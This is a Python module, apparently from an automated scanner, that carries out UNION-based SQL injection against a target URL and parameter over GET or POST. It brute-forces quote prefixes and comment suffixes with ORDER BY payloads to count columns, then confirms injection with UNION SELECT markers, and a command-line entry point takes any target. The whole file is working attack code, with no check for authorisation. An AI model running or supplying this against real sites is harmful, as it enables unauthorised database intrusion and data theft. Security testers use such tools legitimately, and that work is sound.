"""
UNION Engine — automated UNION-based SQL injection.
Supports GET and POST.
"""

from .request_helper import build_request, send_request

PREFIXES = ["'", "')", "'))", "')))", '"', '")', '"))', "')) "]
SUFFIXES = ["-- ", "--", "#", "/*"]


def _send(method, url, param, value, body, content_type, timeout=15):
    fu, fb, h = build_request(method, url, param, value, body, content_type)
    resp, _, _err = send_request(method, fu, fb, h, timeout=timeout)
    return resp


def detect_columns(url, param, base_value="test", max_cols=20,
                   method="GET", body=None, content_type=None):
    for prefix in PREFIXES:
        for suffix in SUFFIXES:
            payload_1 = f"{base_value}{prefix} ORDER BY 1{suffix}"
            r_1 = _send(method, url, param, payload_1, body, content_type)
            if r_1 is None or r_1.status_code >= 500:
                continue

            last_ok = 1
            for n in range(2, max_cols + 1):
                payload_n = f"{base_value}{prefix} ORDER BY {n}{suffix}"
                r_n = _send(method, url, param, payload_n, body, content_type)
                if r_n is None:
                    break
                if r_n.status_code >= 500:
                    return {
                        "columns": last_ok, "prefix": prefix, "suffix": suffix,
                        "evidence": f"ORDER BY {n} → {r_n.status_code} (error), {last_ok} columns",
                    }
                last_ok = n

            if last_ok == max_cols:
                return {
                    "columns": last_ok, "prefix": prefix, "suffix": suffix,
                    "evidence": f"ORDER BY {max_cols} OK — column count ≥ {max_cols}",
                }

    return {"columns": 0, "evidence": "no prefix/suffix combination worked"}


def confirm_union(url, param, columns, prefix, suffix,
                  base_value="test",
                  method="GET", body=None, content_type=None):
    if columns <= 0:
        return {"confirmed": False, "evidence": "no columns detected"}

    markers = [str(1000 + i) for i in range(columns)]
    payload = f"{base_value}{prefix} UNION SELECT {','.join(markers)}{suffix}"

    r = _send(method, url, param, payload, body, content_type)
    if r is None:
        return {"confirmed": False, "evidence": "request failed"}

    body_text = r.text or ""
    found = [m for m in markers if m in body_text]
    if found:
        return {
            "confirmed": True, "columns": columns,
            "markers_found": found, "prefix": prefix, "suffix": suffix,
            "evidence": f"markers found: {found}",
        }
    return {"confirmed": False,
            "evidence": f"no markers in response (tried {markers[:3]}...)"}


def detect_union(url, param, base_value="test",
                 method="GET", body=None, content_type=None):
    col = detect_columns(url, param, base_value=base_value,
                         method=method, body=body, content_type=content_type)
    if col["columns"] == 0:
        return {"confirmed": False, "columns": 0, "evidence": col["evidence"]}

    conf = confirm_union(url, param, col["columns"],
                         col["prefix"], col["suffix"],
                         base_value=base_value,
                         method=method, body=body, content_type=content_type)

    return {
        "confirmed": conf["confirmed"],
        "columns": col["columns"],
        "prefix": col["prefix"],
        "suffix": col["suffix"],
        "evidence": conf.get("evidence", col["evidence"]),
    }


if __name__ == "__main__":
    import sys
    args = sys.argv[1:]
    if len(args) < 2:
        print('usage: python -m core.union_engine "<url>" <param> [base] '
              '[--method POST --body \'...\' --content-type ...]')
        sys.exit(1)

    target = args[0]
    p = args[1]
    base = "test"
    method = "GET"
    body = None
    content_type = None

    i = 2
    while i < len(args):
        a = args[i]
        if a == "--method":
            method = args[i + 1]; i += 2
        elif a == "--body":
            body = args[i + 1]; i += 2
        elif a == "--content-type":
            content_type = args[i + 1]; i += 2
        else:
            base = a; i += 1

    print(f"UNION detection on: {target}")
    print(f"Parameter: {p}  |  Method: {method}\n")

    r = detect_union(target, p, base_value=base,
                     method=method, body=body, content_type=content_type)

    if r["confirmed"]:
        print(f"✅ CONFIRMED UNION injection")
        print(f"   columns: {r['columns']}")
        print(f"   prefix:  {r['prefix']!r}")
        print(f"   suffix:  {r['suffix']!r}")
        print(f"   evidence: {r['evidence']}")
    else:
        print(f"❌ NOT CONFIRMED")
        if r["columns"]:
            print(f"   columns detected: {r['columns']}")
        print(f"   evidence: {r['evidence']}")